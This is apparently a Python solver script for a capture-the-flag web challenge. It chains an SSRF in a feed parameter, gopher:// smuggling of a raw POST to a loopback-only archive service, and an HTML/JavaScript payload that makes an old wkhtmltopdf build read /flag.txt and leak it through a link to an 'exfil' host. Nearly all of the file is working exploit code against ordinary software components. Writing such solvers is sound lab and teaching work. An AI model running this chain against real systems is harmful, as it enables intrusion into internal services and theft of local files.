#!/usr/bin/env python3
"""Autosolver for GroundhogDay.

Chain:
  1. The public console fetches a station feed URL. `?feed=` overrides it,
     and the raw response is reflected back -- that is the SSRF.
  2. http:// reaches the loopback-only archive on 127.0.0.1:8000 and reveals
     `POST /report`, which renders arbitrary HTML to PDF.
  3. SSRF over http:// can only issue GETs, so we pivot to gopher:// to
     smuggle a raw POST.
  4. The archive's PDF engine is a 2018 wkhtmltopdf build, which still allows
     local file access. It also still runs JavaScript, so the payload reads
     /flag.txt with a synchronous XHR and parks the contents in a link href.
     Link targets are stored as literal strings in the PDF, and the archive
     renders uncompressed, so the flag is greppable without a PDF viewer.

     (An <iframe src="file:///flag.txt"> also works and is arguably the more
     obvious payload, but Qt draws that text as glyph indices -- you have to
     base64-decode the document and open it to read the flag by eye.)

Usage: python3 solve.py [base_url]
"""
import base64
import html
import json
import re
import sys
import urllib.parse
import urllib.request

BASE = (sys.argv[1] if len(sys.argv) > 1 else "http://localhost").rstrip("/")
ARCHIVE_HOST = "127.0.0.1"
ARCHIVE_PORT = 8000
TARGET_FILE = "file:///flag.txt"


def console(feed_url):
    """Drive the SSRF and return the raw telemetry the console reflected."""
    data = urllib.parse.urlencode({"feed": feed_url}).encode()
    req = urllib.request.Request(BASE + "/", data=data)  # POST, feed in the body
    with urllib.request.urlopen(req, timeout=40) as resp:
        page = resp.read().decode("utf-8", "replace")
    # The reflection lands in the diagnostics tape, HTML-escaped.
    tape = re.search(r'<pre class="tape">(.*?)</pre>', page, re.S)
    if tape and tape.group(1) == "(no data returned)":
        fault = re.search(r'<p class="fault">(.*?)</p>', page, re.S)
        if fault:
            return html.unescape(fault.group(1))
    return html.unescape(tape.group(1)) if tape else page


def gopher_post(path, body):
    """Build a gopher:// URL that smuggles a raw HTTP POST."""
    request = (
        "POST {path} HTTP/1.1\r\n"
        "Host: {host}:{port}\r\n"
        "Content-Type: application/x-www-form-urlencoded\r\n"
        "Content-Length: {length}\r\n"
        "Connection: close\r\n"
        "\r\n"
        "{body}"
    ).format(
        path=path,
        host=ARCHIVE_HOST,
        port=ARCHIVE_PORT,
        length=len(body.encode()),
        body=body,
    )
    # quote() with an empty safe list so CR, LF and % all survive the trip
    # through the console's URL parsing into curl's gopher handler.
    return "gopher://{host}:{port}/_{payload}".format(
        host=ARCHIVE_HOST,
        port=ARCHIVE_PORT,
        payload=urllib.parse.quote(request, safe=""),
    )


def main():
    print("[1] confirming the SSRF reaches the internal archive")
    page = console("http://{}:{}/".format(ARCHIVE_HOST, ARCHIVE_PORT))
    if "POST /report" not in page:
        print("    ! archive not reachable - is the challenge up?")
        return 1
    print("    archive enumerated, POST /report found")

    print("[2] smuggling a POST through gopher:// to render our own HTML")
    content = (
        '<a id="x" href="http://exfil/none">.</a>'
        "<script>"
        "var r=new XMLHttpRequest();"
        "r.open('GET','" + TARGET_FILE + "',false);"
        "r.send();"
        "document.getElementById('x').href='http://exfil/'+r.responseText;"
        "</script>"
    )
    body = urllib.parse.urlencode({"title": "Feb 2 Summary", "content": content})
    page = console(gopher_post("/report", body))

    if '"encoding": "base64"' not in page:
        print("    ! archive did not return a document; reflected output was:")
        print(page[-800:])
        return 1

    print("[3] decoding the archive document")
    envelope = re.search(r"\{.*\}", page, re.S)
    try:
        pdf = base64.b64decode(json.loads(envelope.group(0))["data"])
    except (AttributeError, ValueError, KeyError) as exc:
        print("    ! could not decode the envelope: {}".format(exc))
        return 1
    print("    {} bytes of PDF".format(len(pdf)))

    print("[4] recovering the flag from the link target")
    text = pdf.decode("latin-1")
    for candidate in re.findall(r"exfil/(\S+?)[\s)>]", text):
        flag = urllib.parse.unquote(urllib.parse.unquote(candidate)).strip()
        if flag.startswith("sun{"):
            print()
            print(flag)
            return 0

    print("    ! no flag in the link targets")
    return 1


if __name__ == "__main__":
    sys.exit(main())
